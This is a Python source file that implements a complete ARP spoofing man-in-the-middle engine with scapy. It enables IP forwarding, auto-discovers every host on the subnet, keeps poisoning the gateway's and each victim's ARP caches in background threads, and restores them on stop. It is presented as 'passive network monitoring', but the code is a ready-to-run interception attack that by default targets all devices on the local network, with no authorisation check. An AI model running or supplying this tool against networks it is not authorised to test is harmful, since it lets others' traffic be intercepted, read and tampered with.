"""
ARP Spoofing Engine for Passive Network Monitoring
Positions the Pi as a man-in-the-middle to capture all network traffic.
"""

import threading
import time
import signal
import subprocess
import logging
import os
from scapy.all import ARP, Ether, sendp, getmacbyip, conf

logger = logging.getLogger(__name__)


class ARPSpoofer:
    """
    ARP Spoofing engine that intercepts traffic by pretending to be the gateway.
    Enables full traffic visibility for passive monitoring.
    """

    def __init__(self, interface, gateway_ip, targets=None):
        """
        Args:
            interface: Network interface to use (e.g., 'eth0', 'wlan0')
            gateway_ip: IP address of the network gateway/router
            targets: List of target IPs to spoof. If None, spoofs entire subnet.
        """
        self.interface = interface
        self.gateway_ip = gateway_ip
        self.targets = targets or []
        self.gateway_mac = None
        self.target_macs = {}
        self.running = False
        self.threads = []
        self._ip_forward_original = None
        self._lock = threading.Lock()

    def _enable_ip_forwarding(self):
        """Enable IP forwarding so Pi acts as a router."""
        try:
            with open('/proc/sys/net/ipv4/ip_forward', 'r') as f:
                self._ip_forward_original = f.read().strip()
            with open('/proc/sys/net/ipv4/ip_forward', 'w') as f:
                f.write('1')
            logger.info("IP forwarding enabled")
        except PermissionError:
            subprocess.run(['sudo', 'sysctl', '-w', 'net.ipv4.ip_forward=1'],
                           capture_output=True, check=True)
            logger.info("IP forwarding enabled via sysctl")
        except Exception as e:
            logger.error(f"Failed to enable IP forwarding: {e}")
            raise

    def _disable_ip_forwarding(self):
        """Restore original IP forwarding state."""
        try:
            val = self._ip_forward_original or '0'
            with open('/proc/sys/net/ipv4/ip_forward', 'w') as f:
                f.write(val)
            logger.info(f"IP forwarding restored to {val}")
        except PermissionError:
            subprocess.run(['sudo', 'sysctl', '-w', f'net.ipv4.ip_forward={val}'],
                           capture_output=True)
        except Exception as e:
            logger.warning(f"Failed to restore IP forwarding: {e}")

    def _get_mac(self, ip):
        """Get MAC address for an IP via ARP lookup."""
        try:
            mac = getmacbyip(ip)
            if mac:
                return mac
        except Exception:
            pass
        logger.warning(f"Could not resolve MAC for {ip}")
        return None

    def _get_interface_subnet(self):
        """Get the actual CIDR subnet from the network interface."""
        import subprocess, ipaddress
        try:
            result = subprocess.run(
                ['ip', '-o', '-4', 'addr', 'show', self.interface],
                capture_output=True, text=True, timeout=5
            )
            for part in result.stdout.split():
                if '/' in part:
                    try:
                        net = ipaddress.IPv4Network(part, strict=False)
                        return net
                    except ValueError:
                        continue
        except Exception as e:
            logger.warning(f"Could not detect subnet from interface: {e}")
        # Fallback: derive from gateway IP with /24
        return ipaddress.IPv4Network(f"{self.gateway_ip}/24", strict=False)

    def _discover_subnet_targets(self):
        """Discover live hosts on the subnet via ARP scan when no targets specified."""
        try:
            from scapy.all import srp
            import ipaddress

            net = self._get_interface_subnet()
            logger.info(f"Discovering live hosts on {net} via ARP scan on {self.interface}...")

            # Get our own IP to exclude
            our_ip = conf.route.route(self.gateway_ip)[1]
            logger.info(f"Our IP: {our_ip}, Gateway: {self.gateway_ip}")

            # Try up to 2 rounds with increasing timeout
            all_responses = {}
            for attempt, timeout in enumerate([4, 6], 1):
                logger.info(f"ARP scan attempt {attempt} (timeout={timeout}s)...")
                try:
                    ans, _ = srp(
                        Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=str(net)),
                        iface=self.interface, timeout=timeout, verbose=False,
                        retry=1
                    )
                    for _, recv in ans:
                        ip = recv[ARP].psrc
                        mac = recv[Ether].src
                        all_responses[ip] = mac
                except Exception as e:
                    logger.warning(f"ARP scan attempt {attempt} error: {e}")

                # If we found hosts beyond gateway+self, stop early
                non_infra = {ip: mac for ip, mac in all_responses.items()
                             if ip != self.gateway_ip and ip != our_ip}
                if non_infra:
                    break

            discovered = []
            for ip, mac in all_responses.items():
                if ip != self.gateway_ip and ip != our_ip:
                    discovered.append(ip)
                    self.target_macs[ip] = mac
                    logger.info(f"Discovered target: {ip} ({mac})")

            logger.info(
                f"ARP scan found {len(all_responses)} total hosts, "
                f"{len(discovered)} targets (excluding gateway & self)"
            )
            return discovered
        except Exception as e:
            logger.error(f"Subnet discovery failed: {e}")
            return []

    def _resolve_addresses(self):
        """Resolve MAC addresses for gateway and all targets."""
        logger.info(f"Resolving gateway MAC for {self.gateway_ip}...")
        self.gateway_mac = self._get_mac(self.gateway_ip)
        if not self.gateway_mac:
            raise RuntimeError(f"Cannot resolve gateway MAC for {self.gateway_ip}")
        logger.info(f"Gateway MAC: {self.gateway_mac}")

        # Auto-discover targets if none specified
        if not self.targets:
            logger.info("No targets specified — auto-discovering subnet hosts...")
            self._discover_subnet_targets()
        else:
            for target_ip in self.targets:
                logger.info(f"Resolving MAC for target {target_ip}...")
                mac = self._get_mac(target_ip)
                if mac:
                    self.target_macs[target_ip] = mac
                    logger.info(f"Target {target_ip} MAC: {mac}")
                else:
                    logger.warning(f"Skipping target {target_ip} - MAC not resolved")

        if not self.target_macs:
            raise RuntimeError(
                "No target devices found on the network. "
                "ARP scan discovered no hosts besides the gateway. "
                "Ensure other devices are online and connected to the same subnet, "
                "or specify target IPs manually. "
                "Also ensure the app is running with root/sudo privileges "
                "(required for raw packet operations)."
            )

    def _spoof(self, target_ip, target_mac):
        """Send spoofed ARP packet to make target think we are the gateway."""
        # Tell target: "I am the gateway"
        pkt_to_target = Ether(dst=target_mac) / ARP(
            op=2,  # ARP Reply
            pdst=target_ip,
            hwdst=target_mac,
            psrc=self.gateway_ip
        )
        # Tell gateway: "I am the target"
        pkt_to_gateway = Ether(dst=self.gateway_mac) / ARP(
            op=2,
            pdst=self.gateway_ip,
            hwdst=self.gateway_mac,
            psrc=target_ip
        )
        sendp(pkt_to_target, iface=self.interface, verbose=False)
        sendp(pkt_to_gateway, iface=self.interface, verbose=False)

    def _restore(self, target_ip, target_mac):
        """Restore correct ARP entries for target and gateway."""
        # Tell target the real gateway MAC
        pkt_to_target = Ether(dst=target_mac) / ARP(
            op=2,
            pdst=target_ip,
            hwdst=target_mac,
            psrc=self.gateway_ip,
            hwsrc=self.gateway_mac
        )
        # Tell gateway the real target MAC
        pkt_to_gateway = Ether(dst=self.gateway_mac) / ARP(
            op=2,
            pdst=self.gateway_ip,
            hwdst=self.gateway_mac,
            psrc=target_ip,
            hwsrc=target_mac
        )
        for _ in range(5):
            sendp(pkt_to_target, iface=self.interface, verbose=False)
            sendp(pkt_to_gateway, iface=self.interface, verbose=False)
            time.sleep(0.2)

    def _spoof_loop(self, target_ip, target_mac):
        """Continuously spoof ARP for a single target."""
        logger.info(f"Spoofing started for {target_ip}")
        while self.running:
            try:
                self._spoof(target_ip, target_mac)
                time.sleep(2)
            except Exception as e:
                logger.error(f"Spoof error for {target_ip}: {e}")
                time.sleep(5)

    def start(self):
        """Start ARP spoofing engine."""
        if self.running:
            logger.warning("ARP Spoofer already running")
            return

        # Check root privileges — required for raw packet operations
        import os
        if os.geteuid() != 0:
            raise RuntimeError(
                "ARP Spoofing requires root privileges. "
                "Please run the application with sudo: sudo python main.py"
            )

        logger.info("Starting ARP Spoofing Engine...")
        self._enable_ip_forwarding()
        self._resolve_addresses()

        self.running = True

        for target_ip, target_mac in self.target_macs.items():
            t = threading.Thread(
                target=self._spoof_loop,
                args=(target_ip, target_mac),
                daemon=True,
                name=f"arp-spoof-{target_ip}"
            )
            self.threads.append(t)
            t.start()

        logger.info(f"ARP Spoofing active for {len(self.target_macs)} targets")

    def stop(self):
        """Stop ARP spoofing and restore network."""
        if not self.running:
            return

        logger.info("Stopping ARP Spoofer - restoring ARP tables...")
        self.running = False

        for t in self.threads:
            t.join(timeout=5)
        self.threads.clear()

        for target_ip, target_mac in self.target_macs.items():
            try:
                self._restore(target_ip, target_mac)
                logger.info(f"Restored ARP for {target_ip}")
            except Exception as e:
                logger.error(f"Failed to restore ARP for {target_ip}: {e}")

        self._disable_ip_forwarding()
        logger.info("ARP Spoofing stopped and network restored")

    def add_target(self, target_ip):
        """Add a new target dynamically."""
        if target_ip in self.target_macs:
            return
        mac = self._get_mac(target_ip)
        if mac:
            self.target_macs[target_ip] = mac
            if self.running:
                t = threading.Thread(
                    target=self._spoof_loop,
                    args=(target_ip, mac),
                    daemon=True,
                    name=f"arp-spoof-{target_ip}"
                )
                self.threads.append(t)
                t.start()
            logger.info(f"Added spoof target: {target_ip}")
        else:
            logger.warning(f"Cannot add target {target_ip} - MAC not resolved")

    def get_status(self):
        """Get current spoofer status."""
        return {
            'running': self.running,
            'interface': self.interface,
            'gateway_ip': self.gateway_ip,
            'gateway_mac': self.gateway_mac,
            'targets': list(self.target_macs.keys()),
            'active_threads': len([t for t in self.threads if t.is_alive()])
        }
